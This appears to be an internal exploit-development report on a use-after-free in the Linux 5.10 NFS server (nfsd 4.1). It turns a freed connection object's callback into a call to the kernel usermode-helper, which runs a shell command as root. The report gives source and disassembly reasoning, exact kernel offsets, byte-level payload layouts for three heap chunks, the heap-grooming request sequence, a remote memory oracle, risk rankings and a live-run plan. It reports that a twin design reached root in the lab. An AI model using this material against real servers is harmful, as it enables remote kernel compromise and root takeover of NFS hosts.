# TF-6 — end-game `svc_xpt_user` callback of a freed `nfsd4_conn`

2026-11-28. Target `5.10.0-46-cloud-amd64` (5.10.262-1), nfsd 4.1/TCP, no
RANDSTRUCT, `DEBUG_LIST=y`, `SLAB_FREELIST_HARDENED=y`, `SLAB_FREELIST_RANDOM=y`,
no `INIT_ON_FREE/ALLOC`, no `DEBUG_ATOMIC_SLEEP`, no KASAN/KFENCE.

Evidence tags: **[SRC]** quoted source (`/tmp/k510`, `kernel/umh.c` v5.10.262),
**[DIS]** disassembly of `/tmp/dbg/.../vmlinux-5.10.0-46-cloud-amd64` or of
`sunrpc.ko` (prior work, `model_xptusers.py`), **[M]** measured in the lab,
**[H]** hypothesis / not measured, **[MOD]** model consequence checked by
`tf_callback_model.py --selftest` (2368 checks, 0 failures).

Deliverables: `experiments/tf_callback_model.py` (pure model + selftest),
`experiments/tf_callback.py` (payload constructor, `--emit-tf2`, `--plan`,
`--dry-run`, live driver).

---

## 0. Verdict

**Feasible, and it is the only end-game that needs neither page+1 nor the
`svc_xprt` address.** One function pointer, called with `rdi = u = A+0x18`,
where `A` is a kmalloc-64 chunk we own and whose address comes from the
in-page leak (§D/§5) :

```
close(fd X) -> svc_tcp_state_change -> XPT_CLOSE -> svc_xprt_enqueue
            -> svc_handle_xprt -> svc_delete_xprt -> call_xpt_users
            -> list_del_init(A+0x18) -> (*(A+0x28))(A+0x18)
```

`call_usermodehelper_exec_work(A+0x18)` sees `subprocess_info` **at** `A+0x18`
(offsetof(work) = 0, pahole), i.e. entirely inside the two chunks `A` and
`A+0x40`; a third chunk `A+0x80` carries `argv[]` and the command. There is
**no stack pivot and no ROP chain** — the gadget hunt (§C.4) shows none exists
that can start from `rdi` — so the design is a single direct call.

---

## 1. A. The primitive is in the source, and the callback *is* re-readable

**[SRC] `net/sunrpc/svc_xprt.c:1012-1023`**

```c
1012 static void call_xpt_users(struct svc_xprt *xprt)
1013 {
1014     struct svc_xpt_user *u;
1015
1016     spin_lock(&xprt->xpt_lock);
1017     while (!list_empty(&xprt->xpt_users)) {
1018         u = list_first_entry(&xprt->xpt_users, struct svc_xpt_user, list);
1019         list_del_init(&u->list);
1020         u->callback(u);
1021     }
1022     spin_unlock(&xprt->xpt_lock);
1023 }
```

* `u` is `head->next`, i.e. the `list_head` **inside the conn object**
  (`cn_xpt_user.list` at `conn+0x18`, `state.h:245-252`), so `u->callback` is
  `*(u+0x10) = *(conn+0x28)` — a plain load **from the freed/reallocated chunk**
  **[DIS]** `sunrpc.ko` `svc_delete_xprt+0xc3..0x127`: `mov 0x1e0(%rbx),%rbp`
  (u = head->next), `call __list_del_entry_valid`, unlink, then
  `mov 0x10(%rbp),%rax … call *%rax` with `rdi = %rbp`. The callback pointer is
  loaded **before** `INIT_LIST_HEAD`, so it cannot be clobbered by the unlink.
* Only writes the kernel performs on the object before the call: `u->list.next`
  and `u->list.prev` (`__list_del` + `INIT_LIST_HEAD`, i.e. `A+0x18` and
  `A+0x20`). Nothing else is touched, and nothing is read except those two
  words and `u+0x10`.
* `spin_lock(&xpt_lock)` is held across the callback (`xpt_lock` = `xprt+0x70`,
  `xpt_users` = `xprt+0x1e0` **[DIS]**) — the callback runs in **atomic
  context** (that is the main risk, §7).

**DEBUG_LIST with self-links passes.** `__list_del_entry_valid`
(`0xffffffff814fc410` **[DIS]**) reads `entry->next`, `entry->prev`, rejects
NULL/`LIST_POISON1/2`, then requires `next->prev == entry` and
`prev->next == entry`; with `next == prev == u` both dereferences land inside
our own chunk and are trivially true. `list_del_init` then writes
`next->prev = prev` and `prev->next = next` (= `A+0x20`, `A+0x18`, same value)
and `INIT_LIST_HEAD(u)`. Every cold path of the validator is `printk(); ud2`
(`0xffffffff818986c2 …`, `0xffffffff814fc46d` **[DIS]**) — a corrupt link is a
**fatal** BUG, not a warning. Hence: the freed chunk must never be closed on
(i.e. never reach `call_xpt_users`) between `kfree(A)` and the reclaim.

**[SRC] registration/lifetime** — why `A` is in `xpt_users` at all:
`alloc_conn()` (`nfs4state.c:1899`) `kmalloc(sizeof(struct nfsd4_conn))` (=64 B,
kmalloc-64), `svc_xprt_get()`, `INIT_LIST_HEAD(&conn->cn_xpt_user.list)`;
`nfsd4_register_conn()` (`nfs4state.c:1928`) sets `cn_xpt_user.callback =
nfsd4_conn_lost` then `register_xpt_user()` (`svc_xprt.h:103-118`, `list_add`
at :115, refused with `-ENOTCONN` if `XPT_CLOSE` is already set).
`nfsd4_del_conns()` (`nfs4state.c:1957`) is the only normal removal.

**Small but important consequence** [SRC `nfs4state.c:1877-1881`]: `free_conn()`
does `svc_xprt_put(cn_xprt)` **then** `kfree(c)`. Our forged free (`cr_principal
= A`) only does `kfree(A)` and leaves the conn in `xpt_users` — the xprt ref is
leaked, so the transport is *not* freed under us: `svc_delete_xprt()` ends with
`svc_xprt_put()` (`svc_xprt.c:1052`) that cannot drop the kref to zero. That is
exactly what we want (the head `xprt+0x1e0` stays alive and still points at
`A+0x18`).

---

## 2. B. Trigger: closing the client socket

**[SRC] `net/sunrpc/svcsock.c:731`** `svc_tcp_state_change()`:
`if (sk->sk_state != TCP_ESTABLISHED) { set_bit(XPT_CLOSE, …); svc_xprt_enqueue(); }`
— an EOF/FIN/RST on the peer therefore sets `XPT_CLOSE` **from the socket
callback**, but `svc_delete_xprt` runs later, in the nfsd thread that dequeues
the xprt:

**[SRC] `net/sunrpc/svc_xprt.c:786-790`**
`svc_handle_xprt(): if (test_bit(XPT_CLOSE, &xprt->xpt_flags)) { … svc_delete_xprt(xprt); }`
and **[SRC] `svc_xprt.c:1028-1053`** `svc_delete_xprt()` →
`test_and_set_bit(XPT_DEAD)`, `xpo_detach`, `list_del_init(&xpt_list)`,
`svc_deferred_dequeue`, **`call_xpt_users(xprt)`**, `svc_xprt_put(xprt)`.

So: `close(fd X)` on the *client* side is the trigger; latency =
"until an idle nfsd thread picks the enqueued xprt" = sub-millisecond on an
idle pool (8 threads, `svc_xprt_enqueue` wakes one) up to a few ms under load.
**[M]** the twin design (`chain_fable.py` P4 = "close ONLY socket X") produced
root in 1.9 s end-to-end; **[H]** the close→`call_xpt_users` slice itself is
the thread wakeup, not more.

Refs that keep the xprt alive: the conn's `svc_xprt_get` (leaked by our forged
free, see §1), the listener/pool refs for a `XPT_TEMP` socket are released by
`svc_delete_xprt` itself. `XPT_DEAD` is a one-shot guard: `call_xpt_users` runs
exactly **once** per transport. Other triggers exist (`svc_xprt_close`,
`svc_age_temp_xprts_now` → `XPT_KILL_TEMP`, `svc_recv`'s stop path) but none is
as cheap/remote as closing our own socket.

Client side we must own socket `X`: **[M]** a fresh socket + `CREATE_SESSION`
puts exactly one conn on that transport ("conn at G after 1 socket, singleton
`xpt_users`", `watch_agent_b2.log:78`; control 40/40 `veh2_delve.log:48`).

---

## 3. C. Callback target

### C.1 `subprocess_info` at `u` — pahole on the target vmlinux

```
struct subprocess_info {          struct work_struct work;       0   (32)
  struct completion *complete;   0x20   const char *path;  0x28
  char **argv; 0x30   char **envp; 0x38   int wait; 0x40  int retval; 0x44
  int (*init)(...); 0x48   void (*cleanup)(...); 0x50   void *data; 0x58
} size 96
```
`__randomize_layout` is inert (no RANDSTRUCT) — layout == declaration order,
`offsetof(work) == 0` **[DIS/`SRC` include/linux/umh.h:22-33]**. With
`u = A+0x18`: `complete A+0x38, path A+0x40, argv A+0x48, envp A+0x50,
wait A+0x58, init A+0x60, cleanup A+0x68, data A+0x70` — the whole struct ends
at `A+0x77`, i.e. **two chunks**.

**Nothing else in the struct is read** when the function is called directly
(not through `queue_work`): `work.data` (`A+0x18`) and `work.entry`
(`A+0x20`/`A+0x28`) are only touched by the workqueue core, `work.func`
(`A+0x30`) only by the executor. `A+0x18`/`A+0x20` are the two words
`call_xpt_users` needs for the list, and `A+0x28` is `entry.prev` — a field our
callback pointer can freely occupy **[MOD] "work.data/entry/func never read"**.

### C.2 `call_usermodehelper_exec_work` (KTEXT+0x9cdc0)

**[SRC] kernel/umh.c:158-180**, **[DIS] 0xffffffff8109cdc0**:
`testb $0x2,0x40(%rdi)` → *sync* branch: `kernel_sigaction(SIGCHLD,DFL)`,
`kernel_thread(call_usermodehelper_exec_async, sub_info, SIGCHLD)` (`edx=0x11`),
`kernel_wait(pid,&sub_info->retval)`, `kernel_sigaction(SIGCHLD,IGN)`,
`comp = xchg(&sub_info->complete,NULL)`, `complete(comp)` or `freeinfo`
(`cleanup()` then `kfree(sub_info)`), return.
*async* branch (`wait & UMH_WAIT_PROC == 0`): `kernel_thread(…, CLONE_PARENT|SIGCHLD)`
(`edx=0x8011`) and **return immediately**.

### C.3 `call_usermodehelper_exec_async` (KTEXT+0x9d020)

**[SRC] kernel/umh.c:65-123**, **[DIS] 0xffffffff8109d020**:
`spin_lock_irq(&current->sighand->siglock); flush_signal_handlers(current,1);
spin_unlock_irq(); current->fs->umask = 0022; set_user_nice(current,0);
new = prepare_kernel_cred(current);` (`-ENOMEM` if NULL) → cap masks →
`if (sub_info->init) { retval = init(sub_info,new); if (retval) {abort_creds;
goto out;} }` → `commit_creds(new)` → `kernel_execve(sub_info->path,
sub_info->argv, sub_info->envp)` → out: `sub_info->retval = retval`;
`if (!(sub_info->wait & UMH_WAIT_PROC)) umh_complete(sub_info)`;
`if (!retval) return 0;` (`return 0` unwinds into `ret_from_fork` → user mode)
`do_exit(0)`.

NULL-safety, verified field by field: `init` → `test %rax,%rax; je`
(0xd0c8) ✔; `cleanup` → `test; je` (0xce53) ✔; `complete` → `xchg; test; je`
(0xce09) ✔; `envp = NULL` ✔ (`fs/exec.c count()` returns 0 for a NULL array).
`wait` must have **bit 1 clear** for the async branch (0xcdc9 `testb $2`).

Because the callback is invoked in a kernel thread (nfsd), `current` is a root
kthread: `prepare_kernel_cred(current)` + `commit_creds` give the exec'd
`/bin/sh` full root credentials. That is the same path `umh` takes for every
`/sbin/modprobe` invocation — the child *is* a kernel-thread-turned-user-process.

### C.4 No pivot, no ROP chain — measured

Byte scan of `.text` (0xffffffff81000000, 12 MiB, `__x86_return_thunk` at
0xffffffff81c025f0 is a plain `c3`):

| pattern | hits | usable |
|---|---|---|
| `48 89 fc` (`mov rsp,rdi`) | 2 | **no**: `asm_call_on_stack+7` (`0xffffffff81a010e7`) is `mov %rdi,%rsp; mov %rdx,%rdi; call *%rsi`, and `exc_xen_hypervisor_callback` (`0xffffffff81a01100`) calls the Xen upcall |
| `57 5c` (`push rdi; pop rsp`) | 6 | **no**: all decode inside other instructions (e.g. `0xffffffff8110612b` = `push %rdi; pop %rsp; add %eax,(%rax)` → fault) |
| `48 87 fc` (`xchg rdi,rsp`) / `mov rsp,rsi` | 0 | — |
| `pop rdi; ret` | 3 | yes (`0xffffffff81075cc0`) |
| `mov [rdi],rsi; jmp __x86_return_thunk` | 8 | yes (`0xffffffff810626d0`, `native_set_pte`) |

Even with the last two, `rsp` is a kernel stack we do not control: a ROP chain
would need a pivot, and the only pivots that exist take `rsp` from `rdi` with a
fixed pop count — with self-links the words at `A+0x18/0x20` **must** be
`A+0x18`, and `A+0x28` is the callback itself, so a `mov rsp,rdi; pop×3; ret`
would re-enter the pivot. **Conclusion: single direct call.**

### C.5 Termination (the head is never released)

With self-links the unlink writes only inside `A`, so `xpt_users.next` still
points at `A+0x18` forever: `call_xpt_users` re-enters the callback as soon as
it returns **[MOD: "self-link + exec_work loops"]**.

* `work` + `UMH_WAIT_PROC` (primary): the callback **blocks inside
  `kernel_wait`** for the whole life of the child, and `umh_complete` (which
  stores the SLUB freepointer into `sub_info->complete` via `kfree(sub_info)`)
  only runs after the child exits. So with a command that never exits
  (`;sleep 3000000`, or `;kill -STOP $$`) there is **exactly one execution**.
  If the command exits, iteration 2 re-runs the callback — the *command* still
  works (path/argv are untouched), but iteration 2's `complete()` is called on
  the freepointer → `complete(garbage)` → spin on a bogus lock: the box is
  wedged **[MOD: "the 2nd iteration is what kills the box"]**. This is why a
  blocking command is mandatory, and why the proof file is written *before* the
  block.
* `async` (alternative, no loop at all): point the callback at
  `call_usermodehelper_exec_async` (+0x9d020) instead. The nfsd thread itself
  becomes `/bin/sh`; it never returns to `call_xpt_users`, so there is no
  second iteration even with a short command. **[H]** unmeasured — the only
  measured twin is the fork variant (§6).
* residual DoS in both cases: `xpt_lock` stays taken (one lock word on a dead
  xprt nobody touches again) and one nfsd thread is consumed. `svc_xprt_put`
  and the `spin_unlock` are never reached. Acceptable: the proof is obtained
  first.

---

## 4. D. Controlling the three chunks, and verifying them remotely

### D.1 The allocator that gives byte-exact, binary, 64-byte chunks

The 64-byte OPEN owner name is **binary** (not a C string):
`nfsd4_decode_open` → `nfsd4_decode_state_owner4` → `nfsd4_decode_opaque`
(`nfs4xdr.c:195-203`, length 1..`NFS4_OPAQUE_LIMIT`=1024) → `alloc_stateowner()`
(`nfs4state.c:4497-4509`) → `xdr_netobj_dup(&sop->so_owner, owner, GFP_KERNEL)`
= `kmemdup(src->data, src->len)` → **`kmalloc(64)` with 64 arbitrary bytes, no
NUL constraint, no terminator**. `find_openstateowner_str_locked`
(`nfs4state.c:537`) is a `memcmp` of the same length, so any byte is legal.

Two consequences:
* the three names must be **distinct** (a duplicate name allocates nothing);
  each payload carries a nonce (chunk A `+0x00..0x03`, chunk S `+0x38..0x3B`,
  chunk T `+0x23` tag byte);
* the *request* must allocate nothing else in kmalloc-64: AUTH_UNIX **uid 0
  with zero supplementary gids** (`groups_alloc(0)` = kmalloc-8) and
  `CLAIM_FH|NOCREATE` (`chain_fable.py:359-372`, **[M]** 240/240 OPENs each put
  their name on a freed chunk, `inst2-reclaim.log:311-330`).

An alternative with the same properties: `EXCHANGE_ID` `co_ownerid`
(`nfs4state.c:2114` `xdr_netobj_dup(&clp->cl_name,…)`), useful if the OPEN path
is unavailable; it costs an `nfs4_client` per call.

### D.2 Probe-friendly encoding (the `groups_equal` oracle)

`nfsd4_sequence()` → `replay_matches_cache()` (`nfs4state.c:3951`) compares the
request credentials with `slot->sl_cred` via `same_creds()`
(`nfs4state.c:2403-2410`) → `groups_equal()` (`nfs4state.c:2374-2382`) reads
`g1->ngroups` at **G+4** and `gid[i]` from **G+8**. So for any chunk address `G`
we can ask: *does the memory at G equal this vector?* — replay answers
**11002** (`nfserr_replay_cache`) iff yes, **10063** (`nfserr_seq_false_retry`)
iff no; the gi of the slot is written by the forged tag, i.e. the arm machinery
we already have. Constraints: `ngroups ∈ [0,14]` at G+4 and the gid words
sorted (nfsd sorts the request's gids with `groups_sort()` in
`svcauth_unix_accept` — hence "sorted" on both sides).

Consequence, and this is new versus `chain_fable`: **chunk A stays
probe-friendly in its final form.** `A+0x00..0x0F` is `cn_persession` (both
words are dead: nothing on the hijack path walks `se_conns`), so the payload
puts `usage=0` at `+0x00`, `ngroups=2` at `+0x04` and two sorted gid words at
`+0x08/+0x0C`. A probe on `A` therefore validates the **real** payload, not a
stamp **[MOD: "oracle matches the final chunk A"]**.

Chunks `A+0x40` and `A+0x80` **cannot** be probe-friendly: `+4` and `+8` are
bits of `path`/`argv` (always `0xff…`), so `ngroups` would be ~2^31 and
`groups_equal` would run off the page. Three ways out, in order of strength:
1. **kcore** (what TF-2 uses today): byte-exact truth, no oracle needed.
2. **LIFO law + chunk A**: with `A` proven, the two neighbours are placed by
   the freelist order (below); **[M]** 20/20 A→S→T in previous work.
3. **stamp-then-swap** (remote-only): reclaim the three chunks with three
   *stamp* payloads (each with `ngroups=2` at +4 and a distinct gid pair at +8,
   which destroys `path`/`argv` but that is fine at this stage), probe all
   three addresses, then free them again via three forged slots and reallocate
   with the real payloads **in the same order** — the mapping is preserved
   because it is the same LIFO sequence. Cost: one extra free/alloc round and
   two more chances to hit the `kfree(A)`-and-close window.

### D.3 LIFO

`free_session_slots()` walks `se_slots[]` in ascending index
(= **descending address**), and each `free_svc_cred` is one inlined `kfree`
(no indirect call) — **[M]** `inst2-reclaim.log:311,330`, `chain_fable.log:45`.
So one `DESTROY_SESSION` on the vehicle frees `A+0x80, A+0x40, A`; the per-CPU
freelist is then `A, A+0x40, A+0x80`, and three OPENs must be sent in the order
`name_A, name_S, name_T` **[MOD: LIFO checks]**. Any extra kmalloc-64
allocation in between (an extra free, an skb, another OPEN) breaks the mapping
— hence: one request, no keepalive, no probe in the same window.

---

## 5. The three payloads (hand-off spec for TF-2)

Inputs: `A` (conn chunk, from the leak), `slide` (from §1.6, pass-1 vote),
`cmd` (≤ 27 bytes), `stamp` (nonce). Generated by
`python3 tf_callback.py --emit-tf2 --A … --slide … --cmd …`; canonical example
for `A = 0xffff888100204000`, slide `0x20000000`, `stamp = 0x5a`,
`cmd = "id>/tmp/p;sleep 3000000"`:

```
chunk A                          chunk A+0x40                   chunk A+0x80
+00 00000000 02000000             d1 53 07 a2 ff ff ff ff        d1 53 07 a2 ff ff ff ff
+08 5a100000 00110000             80 40 20 00 81 88 ff ff        a0 40 20 00 81 88 ff ff
+10 00000000 00000000             98 40 20 00 81 88 ff ff        a4 40 20 00 81 88 ff ff
+18 18402000 8188ffff             02 00 00 00 00 00 00 00        00 00 00 00 00 00 00 00
+20 18402000 8188ffff             00 00 00 00 00 00 00 00        2d 63 00 5a 69 64 3e 2f
+28 c0cd09a1 ffffffff             00 00 00 00 00 00 00 00        74 6d 70 2f 70 3b 73 6c
+30 00000000 00000000             00 00 00 00 00 00 00 00        65 65 70 20 33 30 30 30
+38 00000000 00000000             ff a5 a5 a5 00 00 00 00        30 30 30 00 00 00 00 00
```

Formulas (independent of `A`/`slide`):

| chunk | off | field | value |
|---|---|---|---|
| A | 0x00 | `cn_persession.next` / `work.data` | nonce (DON'T CARE) |
| A | 0x04 | `cn_persession.next+4` | **`ngroups` = 2** (probe) |
| A | 0x08 | `cn_persession.prev` / `work.entry.next` | 2 sorted gids (probe) |
| A | 0x10 | `cn_xprt` | 0 |
| A | 0x18 | `u.list.next` / `work.entry.prev` | **`A+0x18`** (self-link) |
| A | 0x20 | `u.list.prev` / `work.func` | **`A+0x18`** |
| A | 0x28 | **`u.callback`** | **`KTEXT + 0x9cdc0`** (exec_work) |
| A | 0x30 | `cn_session` | 0 (never read) |
| A | 0x38 | `cn_flags` / `sub_info->complete` | 0 |
| A+0x40 | 0x00 | `sub_info->path` | `KTEXT + 0x10753d1` (rodata `"/bin/sh"`) |
| A+0x40 | 0x08 | `sub_info->argv` | `A+0x80` |
| A+0x40 | 0x10 | `sub_info->envp` | `A+0x98` (the NULL at `argv[3]`) |
| A+0x40 | 0x18 | `wait` / `retval` | **2** (`UMH_WAIT_PROC`) / 0 |
| A+0x40 | 0x20 | `init` | 0 |
| A+0x40 | 0x28 | `cleanup` | 0 |
| A+0x40 | 0x30 | `data` | 0 |
| A+0x40 | 0x38 | unused | nonce |
| A+0x80 | 0x00 | `argv[0]` | path |
| A+0x80 | 0x08 | `argv[1]` | `A+0xA0` (`"-c\0"`) |
| A+0x80 | 0x10 | `argv[2]` | `A+0xA4` (cmd) |
| A+0x80 | 0x18 | `argv[3]` | 0 |
| A+0x80 | 0x20 | string | `"-c\0"`, tag byte at `+0x23` (non-zero!), cmd at `+0x24` |

Notes for TF-2: the command must be ≤ 27 bytes (it shares chunk 3 with `-c\0`
and the tag) and must **block** (`;sleep N`), otherwise the loop re-enters; if
`"/bin/sh"` must live inside chunk 3 instead of rodata
(`KTEXT+0x10753d1`, verified), it goes at `A+0xB0` and the command is then
limited to 11 bytes. A 4th known chunk would allow longer strings, a valid
`struct completion` at `A+0x38` (removes the `kfree(A+0x18)` on the way out)
and a non-blocking command.

Wire sequence: `1 DESTROY` on the vehicle (3 forged principals) → `OPEN(name_A)`
→ `OPEN(name_S)` → `OPEN(name_T)` (each `SEQUENCE(cachethis=0)` + `PUTFH(fh)` +
`OPEN(CLAIM_FH|NOCREATE, owner=name)`, AUTH_UNIX uid 0, no gids) → `close(fd X)`.

---

## 6. E. Model and scripts

* `tf_callback_model.py --selftest` → **2368 checks, 0 failures**: offsets vs
  pahole, DEBUG_LIST accept/reject (6 corruption classes), 100 random
  `A`×`slide` payload round-trips (31 field assertions each), exec_async
  semantics (init/complete/cleanup NULL, argv/envp decode, `wait&2`), the
  loop/fork-bomb difference between `self` and real links, the
  `complete(garbage)` second-iteration death, the oracle, LIFO, geometry.
  Memory reads outside the three chunks are hard errors, so the payload cannot
  silently depend on unknown memory.
* `tf_callback.py --selftest` (model + 4 end-to-end plans),
  `--emit-tf2` (the table above), `--dry-run`, and the live driver
  (`establish` → `own_socket_x` → `free_vehicle` → 3×`reclaim` → `trigger` →
  `wait_proof`), which refuses to trigger if any OPEN does not answer 0.

**[M] the twin design already worked in the lab**: `chain_fable.py` (same
chunks, same callback, but with *real* list links read from kcore) →
`3/3` boots, `uid=0(root)`, 0 new dmesg lines (`chain_fable.log:111-115`,
`_run2.log:113-121`, `_run3.log:112-120`). TF-6 differs only in the link words
(`self` instead of `head`) and in `wait=2`; both are covered by the model.

---

## 7. Risks, ranked

1. **Atomic context.** The callback runs with `xpt_lock` held
   (`preempt_count` = 1). `kernel_thread`/`copy_process` and `kernel_execve`
   allocate with `GFP_KERNEL` and cannot sleep. No `DEBUG_ATOMIC_SLEEP`, so no
   BUG is raised, and the fork twin is **[M] 3/3**, but the exact variant
   (`WAIT_PROC`, self-links) is **[H]**. Failure mode: `-ENOMEM` → child
   `do_exit` → no root, box alive.
2. **The free→reclaim window.** Between `kfree(A)` (forged slot) and the third
   `OPEN`, any `XPT_CLOSE` on X runs `call_xpt_users` on the freed chunk
   (`u->prev` = SLUB freepointer at `A+0x20`) → `__list_del_entry_valid` cold
   path → `ud2` → panic. Keep it to one RPC and never `close()` early.
3. **Mapping of chunks 2 and 3** (not probe-friendly, §D.2). If `path` is not
   at `A+0x40`, `kernel_execve` reads a garbage string → `#PF` in kernel
   context (oops, box survives unless `panic_on_oops`), or a silent failure.
4. `complete = 0` ⇒ on the way out `kfree(A+0x18)` stores a freepointer in the
   middle of our page: harmless for the proof, poisons that slab page
   afterwards (**[M]** the twin did this 3/3 with a clean dmesg).
5. Session `S` still links `A` in `se_conns` with `cn_xprt = 0`: destroying `S`
   later dereferences NULL. Only relevant after the fact.
6. `A` must satisfy `(A & 0xfff) + 0x80 + 64 ≤ 0x1000`; otherwise chunks 2/3
   leave the slab page (different cache page, unknown content).

## 8. What TF-2 must deliver

* `A`: address of a **live singleton conn** on a socket we own (`xpt_users`
  has exactly one entry), 64-byte aligned, `(A&0xfff) ≤ 0xf40`.
* `A+0x40` and `A+0x80`: free chunks we can reclaim (their gi's freed), same
  page, contiguous.
* a vehicle session whose forged slots carry `cr_principal = A+0x80, A+0x40, A`
  in that slot-index order (= descending address), and `cr_group_info = 0`.
* the `_text` slide (±0 handling) and a file handle we can `PUTFH`.

## 9. Live run #1 (when the lab is free)

`tf_callback.py --handoff h.json --host … --port …`, with
`cmd = "id>/tmp/p;sleep 3000000"`, `template = work`, `sh = rodata`,
`ngroups = 2`, nonce random. Success = `/tmp/p` written by uid 0 on the server
while the guest stays alive (`dmesg` without `list_del corruption` / `Sleeping
function`/`BUG:`), then a replay of the whole triple in the same boot to
measure the reclaim rate.
